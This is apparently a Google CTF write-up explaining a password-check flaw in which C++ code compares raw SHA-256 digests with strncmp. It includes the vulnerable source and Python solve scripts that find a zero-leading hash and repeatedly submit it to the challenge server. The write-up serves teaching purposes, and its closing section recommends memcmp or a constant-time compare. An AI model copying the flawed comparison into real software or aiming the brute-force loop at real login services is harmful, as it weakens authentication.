# Google CTF — Guess the Password (Easy)

A write-up of a Google CTF beginner challenge where a "timing-attack fix" in C++
accidentally introduces a much bigger vulnerability than the one it was meant to prevent.

## Challenge summary

The server runs a C++ program that generates a random 20-character password on every
loop, then asks you to guess it:

```cpp
#include <iostream>
#include <cstring>
#include <string>
#include <unistd.h>
#include "openssl/sha.h"

using namespace std;

void sha256(const string & inputStr, unsigned char * sha256_output)
{
    SHA256((const unsigned char*)inputStr.c_str(), inputStr.size(), sha256_output);
}

string generateRandomPassword()
{
    string res(20, '.');
    for (int i = 0; i < 20; ++i) {
        res[i] = 'a' + rand() % 26;
    }
    return res;
}

int main() {
    srand(time(0));
    while (1)
    {
        string serverPassword = generateRandomPassword();
        cout << "Password is " << serverPassword.substr(0,5) << "..............." << endl;
        cout << "Your guess: ";
        string userPassword;
        cin >> userPassword;

        // Calculate sha256 hashes to protect from a timing attack.
        char serverPasswordHash[SHA256_DIGEST_LENGTH];
        char userPasswordHash[SHA256_DIGEST_LENGTH];
        sha256(serverPassword, (unsigned char*)serverPasswordHash);
        sha256(userPassword, (unsigned char*)userPasswordHash);

        // DO NOT USE strcmp() as the buffers are not NULL-terminated!!!
        if (strncmp(serverPasswordHash, userPasswordHash, SHA256_DIGEST_LENGTH) == 0) {
            system("cat /flag");
            break;
        }
        cout << "Wrong! Try again in a second..." << endl;
        sleep(1);
    }

    return 0;
}
```

## The vulnerability

The developer knew that comparing a password directly (e.g. with `strcmp()`) is
dangerous because of **timing attacks** — an attacker can measure how long a
comparison takes to leak the password byte-by-byte, since a comparison that matches
more leading characters typically takes a fraction longer to fail.

To defend against this, they hashed both the real password and the guess with
SHA-256 first and compared the *hashes* instead of the raw strings. Hashing before
comparing is a reasonable idea on its own.

The bug is in **how** the hashes are compared:

- `serverPasswordHash` and `userPasswordHash` are raw `char[SHA256_DIGEST_LENGTH]`
  buffers — 32 raw bytes, **not** null-terminated C strings.
- The code compares them with **`strncmp()`**, a function designed for
  null-terminated C strings.
- `strncmp()` stops as soon as it finds a `0x00` byte at the same position in
  *both* buffers, and reports the strings as equal from that point on — even if
  none of the remaining bytes were ever checked.
- A SHA-256 digest is effectively 32 random bytes. Any single byte has a
  **1-in-256 chance of being `0x00`** purely by chance.

So instead of closing the timing side-channel, the fix introduces a much simpler
flaw: a guess doesn't need to equal the real password at all. It only needs its
hash to share a leading `0x00` byte with the real password's hash, at which point
`strncmp()` declares victory early.

The comment in the source (`// DO NOT USE strcmp() as the buffers are not
NULL-terminated!!!`) is itself a clue that something is off here — the author knew
null-termination mattered, but `strncmp()` has the exact same early-stop behavior
as `strcmp()` once it hits a zero byte; it's not a safe replacement for comparing
raw binary data.

## Exploitation strategy

1. **Offline, locally:** brute-force *any* string whose SHA-256 digest happens to
   start with a `0x00` byte. This takes on average ~256 attempts and requires no
   network access at all — we are not breaking SHA-256, just finding one of the
   many inputs that happens to hash to a leading zero byte.
2. **Against the server:** submit that same fixed guess on every connection
   attempt. The server generates a **new random password every loop**, so our
   guess never needs to equal it — we just need the *server's* random password to
   also happen to hash to a leading `0x00` byte on some attempt.
3. Each attempt is an independent ~1-in-256 chance, so on average it takes ~256
   tries (at roughly 1 second per attempt, due to the server's `sleep(1)` on a
   wrong guess) before `strncmp()` short-circuits on the first byte and the
   server runs `system("cat /flag")`.

## Solve scripts

### `find_guess.py` — find a guess whose hash starts with `0x00`

```python
import hashlib

i = 0
while True:
    guess = str(i)
    digest = hashlib.sha256(guess.encode()).digest()
    if digest[0] == 0:
        print("Found guess:", guess)
        break
    i += 1
```

- `hashlib.sha256(...).digest()` returns the raw 32-byte hash (not hex), matching
  what the C++ code compares.
- `digest[0] == 0` checks whether the first byte of the hash is zero.

### `solve.py` — repeatedly submit the guess to the live server

```python
import socket

HOST = "guess-password-easy.2025-bq.ctfcompetition.com"
PORT = 1337
GUESS = "286"  # replace with whatever find_guess.py prints for you

s = socket.create_connection((HOST, PORT))
f = s.makefile("rwb")

attempt = 0
while True:
    line = f.readline()
    if not line:
        print("Connection closed.")
        break
    text = line.decode(errors="replace")

    if not text.startswith("Password is"):
        # leftover prompt text merged with "Wrong!" or the flag — just show it
        print(text.strip())
        continue

    attempt += 1
    f.write((GUESS + "\n").encode())
    f.flush()

    if attempt % 20 == 0:
        print(f"...still trying, attempt {attempt}")
```

Note on the read loop: the server's prompt (`cout << "Your guess: ";`) is printed
**without** a trailing `endl`, so it isn't flushed to the network as its own line.
Trying to `readline()` it separately causes a deadlock, since the server is
waiting for a guess before it sends anything else. The fix is to only look for
lines starting with `"Password is"` and immediately respond to those, letting any
merged prompt/response text get printed as-is.

## Running it

```bash
python find_guess.py
# note the printed guess, then put it into GUESS in solve.py

python solve.py
# prints "Wrong!" roughly once per second; stops automatically
# once a lucky hash collision prints the flag and the connection closes
```

## The underlying lesson

This is a good example of code that *looks* security-conscious — hashing before
comparing, a comment warning about `strcmp()` — while still containing a serious
flaw. The core issue is a **type mismatch**: using a C-string-safe comparison
function (`strncmp()`) on raw binary data that can legitimately contain `0x00`
bytes anywhere in it.

The correct fix would be to use `memcmp()`, which compares an exact number of
bytes with no null-terminator special case — or ideally a constant-time
comparison function designed for comparing secrets, so that neither the
null-byte short-circuit nor a timing side-channel remains.
